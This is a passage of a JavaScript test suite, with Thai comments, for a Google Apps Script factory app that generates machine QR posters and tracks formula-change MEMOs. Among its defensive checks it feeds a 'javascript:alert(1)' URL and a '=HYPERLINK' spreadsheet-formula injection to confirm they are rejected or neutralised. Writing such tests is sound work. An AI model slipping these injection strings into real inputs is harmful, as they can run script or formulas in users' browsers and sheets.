  PENDING.push((async () => {
    form.admMName = "";
    await A.admMachTag("check", true, D(), "admMTagMsg");
    assert.ok(/ใส่ชื่อเครื่อง/.test(els.admMTagMsg.textContent) && !calls.length, "ไม่มีชื่อ → เตือน ไม่สร้างภาพ");
    form.admMName = "Mixer 2";
    ctx.CONFIG.formUrl = "";
    await A.admMachTag("check", true, D(), "admMTagMsg");
    assert.ok(/ยังไม่มีลิงก์ฟอร์มเช็คชีต/.test(els.admMTagMsg.textContent) && !calls.length, "ไม่มีลิงก์ทั้งของเครื่องและของระบบ → บอกว่าไปวางที่ไหน");
    ctx.CONFIG.formUrl = "https://forms.test/g";
    await A.admMachTag("check", true, D(), "admMTagMsg");
    assert.deepStrictEqual(J2(calls.splice(0)), [["poster", "check", "https://forms.test/g", "Mixer 2", "SM-02"], ["save", 1, "QR-เช็คชีต_SM-02.png"]], "ใช้ลิงก์กลางเมื่อเครื่องนี้ไม่มีของตัวเอง · ตัดช่องว่างหัวท้าย");
    form.admMCheckUrl = "https://forms.test/own";
    await A.admMachTag("check", true, D(), "admMTagMsg");
    assert.strictEqual(calls.splice(0)[0][2], "https://forms.test/own", "ลิงก์ของเครื่องนี้มาก่อนลิงก์กลาง (ใช้ค่าที่พิมพ์อยู่ในฟอร์ม ไม่ต้องบันทึกก่อน)");
    form.admMCheckUrl = "javascript:alert(1)";
    await A.admMachTag("check", true, D(), "admMTagMsg");
    assert.ok(/https/.test(els.admMTagMsg.textContent) && !calls.length, "ไม่ใช่ลิงก์ http(s) → ไม่สร้าง QR");
    form.admMCheckUrl = "";
    await A.admMachTag("param", false, D(), "admMTagMsg");
    assert.deepStrictEqual(J2(calls.splice(0)), [["poster", "param", "https://param.test/exec?app=cond&n=Mixer%202", "Mixer 2", "SM-02"], ["print", 1, false]], "พารามิเตอร์ใช้ตัวเดียวกับปุ่มในหน้าพารามิเตอร์ · พิมพ์โปสเตอร์แนวตั้ง");
    await A.admMachTag("tag", false, D(), "admMTagMsg");
    assert.deepStrictEqual(J2(calls.splice(0)), [["tag", "https://x.test/exec?machine=SM-02", "EXT"], ["print", 2, true]], "แท็กเป็น QR แจ้งซ่อมของเครื่อง (รหัสก่อนชื่อ) · พิมพ์แนวนอน");
    form.admMCode = "";
    await A.admMachTag("tag", true, D(), "admMTagMsg");
    const nm = calls.splice(0);
    assert.strictEqual(nm[0][1], "https://x.test/exec?machine=Mixer%202");
    assert.strictEqual(nm[1][2], "แท็ก_Mixer 2.png", "ไม่มีรหัส ใช้ชื่อเป็นชื่อไฟล์");
    ctx.tagDrawPoster = async () => { throw new Error("ลิงก์ยาวเกินกว่าจะทำเป็น QR ได้"); };
    await A.admMachTag("check", true, D(), "admMTagMsg");
    assert.ok(/ยาวเกิน/.test(els.admMTagMsg.textContent), "สร้างภาพล้ม → แสดงเหตุผลที่ช่องข้อความ");
  })());

  // หน้า QR ติดเครื่องจักร: แผงป้าย A5 รายเครื่อง — เฉพาะแอดมิน · เฉพาะเครื่องที่ใช้งาน · ใช้ค่าที่บันทึกในทะเบียน
  ctx.esc = (x) => String(x == null ? "" : x).replace(/[&<>"]/g, (c) => "&#" + c.charCodeAt(0) + ";");
  els.qrA5 = { classList: { hidden: true, add(c) { if (c === "hidden") this.hidden = true; }, remove(c) { if (c === "hidden") this.hidden = false; } }, scrollIntoView() { els.qrA5.scrolled = true; } };
  els.qrA5Machine = { innerHTML: "" }; els.qrA5Msg = { textContent: "", className: "" };
  PENDING.push(Promise.all(PENDING.slice()).then(async () => {      /* รอบล็อกก่อนหน้าจบก่อน — ใช้ calls/stub ร่วมกัน */
    let fetched = 0;
    ctx.gsAuth = async () => { fetched++; return { machines: [] }; };
    ctx.isAdminUser = () => false; ctx.ADM.mach = null;
    await A.qrA5Open();
    assert.ok(els.qrA5.classList.hidden && fetched === 0, "ไม่ใช่แอดมิน → แผงซ่อนอยู่ ไม่ดึงทะเบียน (ข้อมูลลิงก์ฟอร์ม/ผู้รับผิดชอบไม่หลุด)");
    ctx.isAdminUser = () => true;
    ctx.ADM.mach = { machines: [
      { name: "Hot & cold mixer 2", code: "SM-B4-HC-02", active: true, owner: "EXT", location: "อาคาร B4", detail: "SWHL", provider: "Sky win", checkUrl: "https://own.test/chk", paramUrl: "", responsible: "ช่างโฟร์, ช่างเบิร์ด" },
      { name: "เครื่องที่ปิดแล้ว", code: "X", active: false },
      { name: "UV 1", code: "", active: true, owner: "UV" }] };
    await A.qrA5Open();
    assert.ok(!els.qrA5.classList.hidden && fetched === 0, "แอดมิน → แผงโผล่ · มีทะเบียนในหน้าจออยู่แล้วไม่ดึงซ้ำ");
    const opts = els.qrA5Machine.innerHTML;
    assert.strictEqual((opts.match(/<option/g) || []).length, 2, "รายการเลือกมีเฉพาะเครื่องที่ใช้งาน (2 จาก 3)");
    assert.ok(!opts.includes("เครื่องที่ปิดแล้ว"), "เครื่องที่ปิดแล้วไม่ขึ้นในรายการ");
    assert.ok(/<option value="Hot &#38; cold mixer 2" selected>/.test(opts), "เลือกเครื่องแรกให้เป็นค่าเริ่มต้น");
    ctx.ADM.mach = null; await A.qrA5Open();
    assert.strictEqual(fetched, 1, "ยังไม่มีทะเบียน → ดึงจากเซิร์ฟเวอร์หนึ่งครั้ง");
    ctx.ADM.mach = { machines: [{ name: "UV 1", code: "", active: true, owner: "UV" }, { name: "Hot & cold mixer 2", code: "SM-B4-HC-02", active: true, owner: "EXT", location: "อาคาร B4", detail: "SWHL", provider: "Sky win", checkUrl: "https://own.test/chk", paramUrl: "", responsible: "ช่างโฟร์, ช่างเบิร์ด" }] };
    calls.length = 0; ctx.CONFIG.formUrl = "https://forms.test/g";
    ctx.tagDrawPoster = async (k, d, url) => { calls.push(["poster", k, url, d.name, d.code]); return { cv: 1 }; };
    A.qrA5Pick("Hot & cold mixer 2");
    assert.ok(els.qrA5.scrolled, "กดปุ่ม ป้าย A5 บนการ์ด → เลื่อนไปที่แผงและเลือกเครื่องนั้น");
    await A.qrA5Click("check", true);
    assert.deepStrictEqual(J2(calls.splice(0)), [["poster", "check", "https://own.test/chk", "Hot & cold mixer 2", "SM-B4-HC-02"], ["save", 1, "QR-เช็คชีต_SM-B4-HC-02.png"]], "QR เช็คชีตใช้ลิงก์รายเครื่องจากทะเบียน");
    let tagD = null; ctx.tagDrawNameTag = async (d, url) => { tagD = d; calls.push(["tag", url]); return { cv: 2 }; };
    await A.qrA5Click("tag", false);
    assert.ok(tagD && tagD.owner === "EXT" && tagD.responsible === "ช่างโฟร์, ช่างเบิร์ด" && tagD.location === "อาคาร B4", "แท็กได้ผู้ดูแล + ผู้รับผิดชอบหลายคน + อาคาร จากทะเบียน");
    // QR เปลี่ยนสูตร: ใช้ลิงก์ฟอร์มเปลี่ยนสูตรของเครื่องนั้น · ไม่มีลิงก์ = บอกว่าไปวางที่ทะเบียน ไม่ถอยไปใช้ลิงก์เช็คชีต
    assert.ok(A.TAG_KIND.formula && A.TAG_KIND.formula.file === "QR-เปลี่ยนสูตร" && A.TAG_KIND.formula.steps.length === 3, "โปสเตอร์ชนิดเปลี่ยนสูตรมีครบ ชื่อไฟล์ + 3 ขั้นตอน");
    calls.length = 0; A.qrA5Pick("Hot & cold mixer 2");
    await A.qrA5Click("formula", true);
    assert.ok(/ยังไม่มีลิงก์ฟอร์มเปลี่ยนสูตร/.test(els.qrA5Msg.textContent) && calls.length === 0, "เครื่องที่ยังไม่ตั้งลิงก์ → เตือน ไม่สร้างภาพ (ไม่เอาลิงก์เช็คชีตมาแทน)");
    ctx.ADM.mach.machines[1].formulaUrl = "https://forms.gle/mix2";
    await A.qrA5Click("formula", true);
    assert.deepStrictEqual(J2(calls.splice(0)), [["poster", "formula", "https://forms.gle/mix2", "Hot & cold mixer 2", "SM-B4-HC-02"], ["save", 1, "QR-เปลี่ยนสูตร_SM-B4-HC-02.png"]], "QR เปลี่ยนสูตรใช้ลิงก์ฟอร์มรายเครื่องจากทะเบียน");
    calls.length = 0; A.qrA5Pick("ไม่มีเครื่องนี้");
    assert.ok(/<option value="Hot &#38; cold mixer 2"/.test(els.qrA5Machine.innerHTML) && /selected/.test(els.qrA5Machine.innerHTML), "ชื่อที่ไม่มีในทะเบียน → กลับไปเลือกเครื่องแรก ไม่ค้างค่าเสีย");
  }));

  // ปุ่มอยู่หน้า QR ติดเครื่องจักร (ย้ายมาจากฟอร์มในตั้งค่าระบบ) · ตัวจัดการ · ฟอร์มตั้งค่าเหลือแค่ตัวชี้ไปหน้า QR
  const indexHtml = require("fs").readFileSync("gas/index.html", "utf8");
  ["check", "param", "formula", "tag"].forEach((k) => ["Png", "Print"].forEach((m) => assert.ok(indexHtml.includes('id="qrT' + k + m + '"'), "ขาดปุ่ม qrT" + k + m + " ในหน้า QR")));
  assert.ok(/id="qrA5"[^>]*no-print hidden/.test(indexHtml) && indexHtml.includes('id="qrA5Machine"'), "แผงป้าย A5 ซ่อนไว้ก่อน (แสดงเฉพาะแอดมิน) และไม่ติดไปกับการพิมพ์สติกเกอร์");
  assert.ok(app.includes("/^qrT(check|param|formula|tag)(Png|Print)$/.exec(id)") && app.includes('await qrA5Click(mt[1], mt[2] === "Png")'), "ปุ่มหน้า QR ต้องต่อกับ qrA5Click");
  assert.ok(!/id="admMT(check|param|tag)(Png|Print)"/.test(app) && !app.includes("admMachDraft"), "ฟอร์มในตั้งค่าไม่มีปุ่มทำป้ายซ้ำสองที่ และไม่เหลือโค้ดฉบับร่างจากฟอร์ม");
  assert.ok(app.includes('id="admMGoQr"') && app.includes('if (id === "admMGoQr") { qrA5Sel = btn.dataset.m; showTab("qr"); return; }'), "ฟอร์มมีปุ่มพาไปหน้า QR พร้อมเลือกเครื่องนี้ไว้ให้");
  assert.ok(app.includes('if (name === "qr") { renderQr(); qrA5Open(); }') && app.includes('data-qr-a5="'), "เปิดแท็บ QR แล้วโหลดแผง A5 · การ์ดแต่ละเครื่องมีปุ่มไปทำป้าย A5");
  assert.ok(src.includes('"@page { size: A5 " + (landscape ? "landscape" : "portrait") + "; margin: 0; }"'), "ตั้งหน้ากระดาษ A5 ไม่เว้นขอบตอนพิมพ์");
  assert.ok(/#tagPrintRoot \.tp-p \{ width: 148mm; height: 210mm; \}/.test(sty) && /#tagPrintRoot \.tp-l \{ width: 210mm; height: 148mm; \}/.test(sty) && /body\.tag-printing > \*:not\(#tagPrintRoot\) \{ display: none !important; \}/.test(sty), "CSS พิมพ์: ภาพเต็มหน้า A5 ซ่อนส่วนอื่น");
}
// ═══ เปลี่ยนสูตรผลิต: ฟอร์ม → รายการคำขอ → ออก MEMO (ล็อกเลข/สถานะ/สำเนา) ═══
{
  const J = (o) => JSON.parse(JSON.stringify(o));
  const mkSheet = (name, rows) => {
    const data = rows.map((r) => r.slice());
    const sh = { name, data, formUrl: "", getName: () => sh.name, setName(n) { sh.name = n; return sh; }, getLastRow: () => data.length,
      getDataRange: () => ({ getValues: () => data.map((r) => r.slice()) }), setFrozenRows() {}, getFormUrl: () => sh.formUrl,
      appendRow(r) { data.push(r.slice()); },
      getRange(r, c, h, w) {
        const rg = { getValues() { const o = []; for (let i = 0; i < (h || 1); i++) o.push((data[r - 1 + i] || []).slice(c - 1, c - 1 + (w || 1))); return o; },
          setValues(vs) { vs.forEach((row, i) => { data[r - 1 + i] = data[r - 1 + i] || []; row.forEach((v, j) => { data[r - 1 + i][c - 1 + j] = v; }); }); return rg; },
          setValue(v) { data[r - 1] = data[r - 1] || []; data[r - 1][c - 1] = v; return rg; }, setFontWeight() { return rg; }, setBackground() { return rg; } };
        return rg;
      } };
    return sh;
  };
  const HEAD = ["ประทับเวลา", "เครื่องจักร", "ผู้ขอ", "ผลิตภัณฑ์/สูตรที่เกี่ยวข้อง", "วันที่เริ่มใช้สูตรใหม่", "หน่วยของสัดส่วน",
    "วัตถุดิบ 1", "สัดส่วนเดิม 1", "สัดส่วนใหม่ 1", "วัตถุดิบ 2", "สัดส่วนเดิม 2", "สัดส่วนใหม่ 2", "วัตถุดิบ 3", "สัดส่วนเดิม 3", "สัดส่วนใหม่ 3",
    "วัตถุดิบ 4", "สัดส่วนเดิม 4", "สัดส่วนใหม่ 4", "วัตถุดิบ 5", "สัดส่วนเดิม 5", "สัดส่วนใหม่ 5", "วัตถุดิบ 6", "สัดส่วนเดิม 6", "สัดส่วนใหม่ 6",
    "เหตุผล/จุดประสงค์", "ผลกระทบต่อคุณภาพ/ข้อควรระวัง"];
  const row = (o) => { const r = new Array(HEAD.length).fill(""); Object.keys(o).forEach((k) => { r[HEAD.indexOf(k)] = o[k]; }); return r; };
  const R1 = row({ "ประทับเวลา": new Date("2026-11-20T03:15:00Z"), "เครื่องจักร": "Hot and cold mixer 2", "ผู้ขอ": "ช่างอทิป", "ผลิตภัณฑ์/สูตรที่เกี่ยวข้อง": "SPC Click lock",
    "วันที่เริ่มใช้สูตรใหม่": new Date("2026-12-01T00:00:00Z"), "หน่วยของสัดส่วน": "%", "วัตถุดิบ 1": "recycle", "สัดส่วนเดิม 1": 19, "สัดส่วนใหม่ 1": "25",
    "วัตถุดิบ 2": "CaCO3", "สัดส่วนเดิม 2": "30", "สัดส่วนใหม่ 2": "28.5", "เหตุผล/จุดประสงค์": "ลดต้นทุนวัตถุดิบ", "ผลกระทบต่อคุณภาพ/ข้อควรระวัง": "ติดตามค่า Impact" });
  const R2 = row({ "ประทับเวลา": new Date("2026-11-22T05:00:00Z"), "เครื่องจักร": "Hot and cold mixer 1", "ผู้ขอ": "ช่างวิชัย", "หน่วยของสัดส่วน": "กก./แบตช์",
    "วัตถุดิบ 1": "ผงสี", "สัดส่วนเดิม 1": "", "สัดส่วนใหม่ 1": 2, "เหตุผล/จุดประสงค์": "เพิ่มสีใหม่" });
  const BLANK = row({});
  const cfgMap = {};
  const mkEnv = (today) => {
    const sheets = [mkSheet("เปลี่ยนสูตร", [HEAD, R1, BLANK, R2])];
    const ss = { getId: () => "SS1", getSheets: () => sheets, getSheetByName: (n) => sheets.filter((x) => x.name === n)[0] || null,
      insertSheet(n) { const x = mkSheet(n, []); sheets.push(x); return x; } };
    const audits = [];
    const g = {};
    vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8") + "\n" + fs.readFileSync("gas/Forms.gs", "utf8") + "\n" + fs.readFileSync("gas/FormulaMemo.gs", "utf8"), g);
    g.ss_ = () => ss; g.fmToday_ = () => today; g.writeAudit_ = (a, id, d, who) => audits.push({ a, id, d: J(d), who });
    g.LockService = { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) };
    g.Utilities = { formatDate: (d) => new Date(d.getTime() + 7 * 3600e3).toISOString().slice(0, 10), sleep() {} };
    g.Logger = { log() {} };
    g.cfg_ = (k, f) => (cfgMap[k] === undefined || cfgMap[k] === "" ? f : cfgMap[k]);
    const USERS = { tech: { name: "ช่างเอ", r: 1 }, lead: { name: "หัวหน้าบี", r: 2 }, admin: { name: "ผจก.ซี", r: 3 } };
    g.requireAuth_ = (tk, role) => { const u = USERS[tk]; if (!u) throw new Error("ต้องเข้าสู่ระบบก่อน"); if (u.r < (g.RANK[role] || 0)) throw new Error("บัญชีนี้ไม่มีสิทธิ์ทำรายการนี้"); return { name: u.name, role: role }; };
    return { g, ss, sheets, audits };
  };

  // ── ยังไม่มีชีตคำตอบ
  let E = mkEnv("2026-11-28");
  E.sheets.shift();
  let p = J(E.g.apiFormulaList("lead"));
  assert.ok(p.missing && p.reqs.length === 0, "ยังไม่มีชีตคำตอบ → missing ไม่ใช่ error");
  assert.throws(() => E.g.apiFormulaIssue("lead", "r2|x"), /ยังไม่มีชีต "เปลี่ยนสูตร"/);

  // ── อ่านคำตอบ
  E = mkEnv("2026-11-28");
  assert.throws(() => E.g.apiFormulaList("tech"), /ไม่มีสิทธิ์/, "ช่างดูหน้านี้ไม่ได้");
  p = J(E.g.apiFormulaList("lead"));
  assert.strictEqual(p.reqs.length, 2, "แถวว่างถูกข้าม");
  assert.deepStrictEqual(p.reqs.map((r) => r.machine), ["Hot and cold mixer 1", "Hot and cold mixer 2"], "ใหม่สุดก่อน");
  const q2 = p.reqs[1];
  assert.deepStrictEqual([q2.row, q2.who, q2.product, q2.start, q2.unit, q2.lines.length], [2, "ช่างอทิป", "SPC Click lock", "2026-12-01", "%", 2]);
  assert.ok(/^r2\|2026-11-20T03:15:00/.test(q2.key), "key = แถว + เวลาประทับ");
  assert.deepStrictEqual(q2.lines, [{ name: "recycle", from: 19, to: 25 }, { name: "CaCO3", from: 30, to: 28.5 }], "ตัวเลขจากข้อความถูกแปลงเป็นตัวเลข");
  assert.deepStrictEqual(p.reqs[0].lines, [{ name: "ผงสี", from: "", to: 2 }], "วัตถุดิบใหม่ ไม่มีสัดส่วนเดิม");
  assert.strictEqual(p.reqs[0].unit, "กก./แบตช์");
  assert.ok(p.reqs.every((r) => r.memo === null) && p.badCols.length === 0);
  assert.ok(p.cfg.to === "ผจก.โรงงาน และ ฝ่ายบริหาร" && p.cfg.cc === "หัวหน้าแผนกควบคุมคุณภาพ" && p.cfg.approver1 === "ผจก.โรงงาน", "ค่าตั้งต้นตามตัวอย่าง MEMO");
  assert.ok(g_has(E.g.configDefaults_(), ["MEMO ถึง", "MEMO สำเนาถึง", "MEMO ผู้อนุมัติ 1", "MEMO ผู้อนุมัติ 2"]), "ค่า MEMO อยู่ในหน้าตั้งค่า (แก้ได้)");
  function g_has(rows, keys) { const have = rows.map((r) => r[0]); return keys.every((k) => have.includes(k)); }

  // ── ขาดคอลัมน์ที่จำเป็น → แจ้งชัด
  const E0 = mkEnv("2026-11-28");
  E0.sheets[0].data[0][2] = "ชื่อผู้ขอ";
  assert.deepStrictEqual(J(E0.g.apiFormulaList("lead")).badCols, ["ผู้ขอ"]);
  assert.throws(() => E0.g.apiFormulaIssue("lead", q2.key), /ขาดคอลัมน์: ผู้ขอ/);

  // ── ออก MEMO
  assert.throws(() => E.g.apiFormulaIssue("tech", q2.key), /ไม่มีสิทธิ์/);
  assert.throws(() => E.g.apiFormulaIssue("lead", "r9|nope"), /ไม่พบคำขอนี้/);
  p = J(E.g.apiFormulaIssue("lead", q2.key));
  const m1 = p.reqs.find((r) => r.key === q2.key).memo;
  assert.deepStrictEqual([m1.no, m1.status, m1.issuedAt, m1.issuedBy], ["MEMO-สูตร-69-001", "รอเซ็น", "2026-11-28", "หัวหน้าบี"], "เลข = MEMO-สูตร-<พ.ศ. 2 หลัก>-<ลำดับ 3 หลัก>");
  const led = E.ss.getSheetByName("MEMO-สูตร");
  assert.deepStrictEqual(J(led.data[0]), J(E.g.MEMO_HEAD), "สมุดสร้างเองพร้อมหัวคอลัมน์");
  assert.strictEqual(led.data[1][7], "รอเซ็น");
  assert.ok(E.audits.some((a) => a.a === "ออก MEMO เปลี่ยนสูตร" && a.id === "MEMO-สูตร-69-001"), "ลง Audit");
  assert.throws(() => E.g.apiFormulaIssue("lead", q2.key), /ออก MEMO แล้ว \(MEMO-สูตร-69-001 · รอเซ็น\)/, "กดซ้ำ/สองคนพร้อมกัน → ใบเดียว");
  p = J(E.g.apiFormulaIssue("lead", p.reqs[0].key));
  assert.strictEqual(p.reqs[0].memo.no, "MEMO-สูตร-69-002", "ลำดับต่อกัน");

  // ── สำเนา: แก้ชีตหลังออก MEMO ต้องไม่เปลี่ยนเอกสาร
  E.sheets[0].data[1][HEAD.indexOf("เหตุผล/จุดประสงค์")] = "เปลี่ยนเหตุผลทีหลัง";
  E.sheets[0].data[1][HEAD.indexOf("สัดส่วนใหม่ 1")] = 99;
  p = J(E.g.apiFormulaList("lead"));
  const sn = p.memos.find((m) => m.no === "MEMO-สูตร-69-001").snap;
  assert.strictEqual(sn.reason, "ลดต้นทุนวัตถุดิบ", "MEMO ที่ออกแล้วใช้ข้อมูลตอนออก ไม่ตามชีตที่ถูกแก้");
  assert.deepStrictEqual(sn.lines[0], { name: "recycle", from: 19, to: 25 });
  assert.ok(sn.cfg.company && sn.cfg.approver1 === "ผจก.โรงงาน" && sn.issuedBy === "หัวหน้าบี" && sn.requestedAt.startsWith("2026-11-20"), "ถ่ายค่าหัวกระดาษ/ผู้ออกไว้ด้วย");
  E.sheets[0].data[1][HEAD.indexOf("เหตุผล/จุดประสงค์")] = "ลดต้นทุนวัตถุดิบ"; E.sheets[0].data[1][HEAD.indexOf("สัดส่วนใหม่ 1")] = "25";

  // ── ลงผลเซ็น
  const D = (extra) => Object.assign({ by: "คุณสมศักดิ์ (ผจก.โรงงาน)", date: "2026-11-28", note: "" }, extra);
  assert.throws(() => E.g.apiFormulaDecide("lead", "MEMO-สูตร-69-001", "อนุมัติ", D()), /ไม่มีสิทธิ์/, "หัวหน้างานลงผลเซ็นไม่ได้ (ผู้จัดการ/แอดมินขึ้นไป)");
  assert.throws(() => E.g.apiFormulaDecide("admin", "MEMO-สูตร-69-001", "ก็ได้", D()), /ผลต้องเป็น/);
  assert.throws(() => E.g.apiFormulaDecide("admin", "MEMO-สูตร-69-001", "อนุมัติ", D({ by: " " })), /ชื่อผู้ลงนาม/);
  assert.throws(() => E.g.apiFormulaDecide("admin", "MEMO-สูตร-69-001", "อนุมัติ", D({ date: "2026-12-01" })), /อนาคต/);
  assert.throws(() => E.g.apiFormulaDecide("admin", "MEMO-สูตร-69-001", "อนุมัติ", D({ date: "28/11/2026" })), /วันที่เซ็นไม่ถูกต้อง/);
  assert.throws(() => E.g.apiFormulaDecide("admin", "MEMO-สูตร-69-001", "ไม่อนุมัติ", D()), /ต้องใส่เหตุผล/, "ไม่อนุมัติต้องมีเหตุผล");
  assert.throws(() => E.g.apiFormulaDecide("admin", "MEMO-สูตร-69-999", "อนุมัติ", D()), /ไม่พบ MEMO/);
  p = J(E.g.apiFormulaDecide("admin", "MEMO-สูตร-69-001", "อนุมัติ", D()));
  const ok1 = p.memos.find((m) => m.no === "MEMO-สูตร-69-001");
  assert.deepStrictEqual([ok1.status, ok1.decidedBy, ok1.decidedAt], ["อนุมัติ", "คุณสมศักดิ์ (ผจก.โรงงาน)", "2026-11-28"]);
  assert.strictEqual(ok1.issuedBy, "หัวหน้าบี", "ลงผลแล้วชื่อผู้ออกไม่ถูกทับ");
  assert.ok(E.audits.some((a) => a.a === "ลงผลเซ็น MEMO เปลี่ยนสูตร" && a.d[0].oldValue === "รอเซ็น" && /อนุมัติ/.test(a.d[0].newValue)), "ลง Audit ค่าเดิม → ใหม่");
  assert.throws(() => E.g.apiFormulaDecide("admin", "MEMO-สูตร-69-001", "ไม่อนุมัติ", D({ note: "x" })), /ลงผลซ้ำ\/แก้ไม่ได้/, "ลงผลแล้วล็อก");
  assert.throws(() => E.g.apiFormulaVoid("lead", "MEMO-สูตร-69-001", "ออกผิด"), /ยกเลิกไม่ได้/, "ใบที่อนุมัติแล้วยกเลิกไม่ได้");
  assert.throws(() => E.g.apiFormulaIssue("lead", q2.key), /ออก MEMO แล้ว \(MEMO-สูตร-69-001 · อนุมัติ\)/, "อนุมัติแล้วออกใบใหม่ให้คำขอเดิมไม่ได้");
  p = J(E.g.apiFormulaDecide("admin", "MEMO-สูตร-69-002", "ไม่อนุมัติ", D({ note: "รอผลทดสอบ Impact" })));
  assert.deepStrictEqual([p.reqs[0].memo.status, p.reqs[0].memo.note], ["ไม่อนุมัติ", "รอผลทดสอบ Impact"]);
  assert.throws(() => E.g.apiFormulaIssue("lead", p.reqs[0].key), /ออก MEMO แล้ว/, "ไม่อนุมัติ = คำขอปิด (ให้ช่างกรอกใหม่) ไม่ออกใบซ้ำ");

  // ── ยกเลิก + ออกใหม่ (เลขเดิมไม่ถูกใช้ซ้ำ)
  const E2 = mkEnv("2026-11-28");
  const k1 = J(E2.g.apiFormulaList("lead")).reqs[1].key;
  E2.g.apiFormulaIssue("lead", k1);
  assert.throws(() => E2.g.apiFormulaVoid("tech", "MEMO-สูตร-69-001", "x"), /ไม่มีสิทธิ์/);
  assert.throws(() => E2.g.apiFormulaVoid("lead", "MEMO-สูตร-69-001", "  "), /เหตุผลที่ยกเลิก/);
  p = J(E2.g.apiFormulaVoid("lead", "MEMO-สูตร-69-001", "กรอกวัตถุดิบผิดตัว"));
  assert.deepStrictEqual([p.reqs[1].memo.status, p.reqs[1].memo.note], ["ยกเลิก", "กรอกวัตถุดิบผิดตัว"]);
  assert.throws(() => E2.g.apiFormulaVoid("lead", "MEMO-สูตร-69-001", "ซ้ำ"), /ยกเลิกไม่ได้/);
  p = J(E2.g.apiFormulaIssue("lead", k1));
  assert.strictEqual(p.reqs[1].memo.no, "MEMO-สูตร-69-002", "ออกใหม่ได้เลขใหม่ ไม่ใช้เลขของใบที่ยกเลิก");
  assert.strictEqual(p.memos.length, 2, "ใบที่ยกเลิกยังอยู่ในสมุด (หลักฐาน)");

  // ── ข้อมูลไม่ครบ ออกไม่ได้
  const E3 = mkEnv("2026-11-28");
  E3.sheets[0].data[1][HEAD.indexOf("เหตุผล/จุดประสงค์")] = "";
  const kk = J(E3.g.apiFormulaList("lead")).reqs[1].key;
  assert.throws(() => E3.g.apiFormulaIssue("lead", kk), /เหตุผล/);
  E3.sheets[0].data[1][HEAD.indexOf("เหตุผล/จุดประสงค์")] = "ok"; E3.sheets[0].data[1][HEAD.indexOf("สัดส่วนใหม่ 1")] = ""; E3.sheets[0].data[1][HEAD.indexOf("สัดส่วนเดิม 1")] = "";
  assert.throws(() => E3.g.apiFormulaIssue("lead", kk), /ไม่มีทั้งสัดส่วนเดิมและสัดส่วนใหม่/);
  E3.sheets[0].data[1][HEAD.indexOf("วัตถุดิบ 1")] = ""; E3.sheets[0].data[1][HEAD.indexOf("วัตถุดิบ 2")] = "";
  assert.throws(() => E3.g.apiFormulaIssue("lead", kk), /ไม่มีรายการวัตถุดิบ/);

  // ── ข้ามปี: ลำดับเริ่มใหม่ · ปี พ.ศ. 2 หลักมีเลขศูนย์นำ
  const E4 = mkEnv("2027-01-05");
  const k4 = J(E4.g.apiFormulaList("lead")).reqs[1].key;
  assert.strictEqual(J(E4.g.apiFormulaIssue("lead", k4)).reqs[1].memo.no, "MEMO-สูตร-70-001");
  const E5 = mkEnv("2026-11-28");
  E5.g.apiFormulaIssue("lead", J(E5.g.apiFormulaList("lead")).reqs[1].key);
  E5.g.fmToday_ = () => "2027-01-05";
  assert.strictEqual(J(E5.g.apiFormulaIssue("lead", J(E5.g.apiFormulaList("lead")).reqs[0].key)).reqs[0].memo.no, "MEMO-สูตร-70-001", "ปีใหม่เริ่มลำดับ 001 ใหม่ (ปีเก่าไม่ปน)");

  // ── ค่าหัวกระดาษแก้ได้ในหน้าตั้งค่า และถูกถ่ายลงใบตอนออก
  cfgMap["MEMO ถึง"] = "ผจก.โรงงาน"; cfgMap["MEMO ผู้อนุมัติ 2"] = "กรรมการผู้จัดการ";
  const E6 = mkEnv("2026-11-28");
  const p6 = J(E6.g.apiFormulaIssue("lead", J(E6.g.apiFormulaList("lead")).reqs[1].key));
  assert.deepStrictEqual([p6.memos[0].snap.cfg.to, p6.memos[0].snap.cfg.approver2], ["ผจก.โรงงาน", "กรรมการผู้จัดการ"]);
  delete cfgMap["MEMO ถึง"]; delete cfgMap["MEMO ผู้อนุมัติ 2"];

  // ── สูตรหลุดลงชีต: ชื่อที่ขึ้นต้น = ถูกกัน
  const E7 = mkEnv("2026-11-28");
  E7.sheets[0].data[1][HEAD.indexOf("ผู้ขอ")] = '=HYPERLINK("http://x")';
  E7.g.apiFormulaIssue("lead", J(E7.g.apiFormulaList("lead")).reqs[1].key);
  assert.strictEqual(E7.ss.getSheetByName("MEMO-สูตร").data[1][6][0], "'", "ผู้ขอที่ขึ้นต้นด้วย = ไม่กลายเป็นสูตรในสมุด MEMO");

  // ── ตัวสร้างฟอร์ม: ชื่อคำถามต้องตรงกับที่ระบบอ่าน
  const spec = E.g.formulaFormSpec_(["Hot and cold mixer 1", "Hot and cold mixer 2"]);
  const titles = spec.filter((x) => x.kind !== "section").map((x) => x.title);
  const need = [E.g.FORMULA_Q.machine, E.g.FORMULA_Q.who, E.g.FORMULA_Q.reason, E.g.FORMULA_Q.start, E.g.FORMULA_Q.unit, E.g.FORMULA_Q.product, E.g.FORMULA_Q.impact];
  for (let n = 1; n <= 6; n++) need.push("วัตถุดิบ " + n, "สัดส่วนเดิม " + n, "สัดส่วนใหม่ " + n);
  assert.deepStrictEqual(J(titles).sort(), J(need).sort(), "ข้อถามในฟอร์ม = คอลัมน์ที่หน้าจออ่านทุกตัว ไม่ขาดไม่เกิน");
  assert.deepStrictEqual(J(spec.filter((x) => x.required).map((x) => x.title)), ["เครื่องจักร", "ผู้ขอ", "หน่วยของสัดส่วน", "วัตถุดิบ 1", "เหตุผล/จุดประสงค์"], "บังคับกรอกเฉพาะที่ MEMO ต้องใช้");
  assert.strictEqual(titles.filter((t) => /^วัตถุดิบ \d$/.test(t)).length, 6);
  assert.deepStrictEqual(Array.from(new Set(titles)).length, titles.length, "ชื่อคำถามไม่ซ้ำ (หัวคอลัมน์ซ้ำจะอ่านผิดช่อง)");

  const F = mkEnv("2026-11-28");
  F.sheets.shift();                                                   // ยังไม่มีชีตคำตอบ
  F.g.machines_ = () => [{ name: "Extrusion 1" }, { name: "Hot and cold mixer 1" }, { name: "Hot and cold mixer 2" }, { name: "UV 1" }];
  const items = [], formsMade = [];
  const chain = (o) => new Proxy(o, { get: (t, k) => (k in t ? t[k] : (...a) => { t.calls = (t.calls || []).concat([[k, a]]); return chain(t); }) });
  const mkItem = (kind) => { const it = chain({ kind }); items.push(it); return it; };
  const form = chain({ getId: () => "FORM1", getPublishedUrl: () => "https://forms.test/p", getEditUrl: () => "https://forms.test/e",
    addListItem: () => mkItem("list"), addMultipleChoiceItem: () => mkItem("radio"), addDateItem: () => mkItem("date"), addParagraphTextItem: () => mkItem("para"),
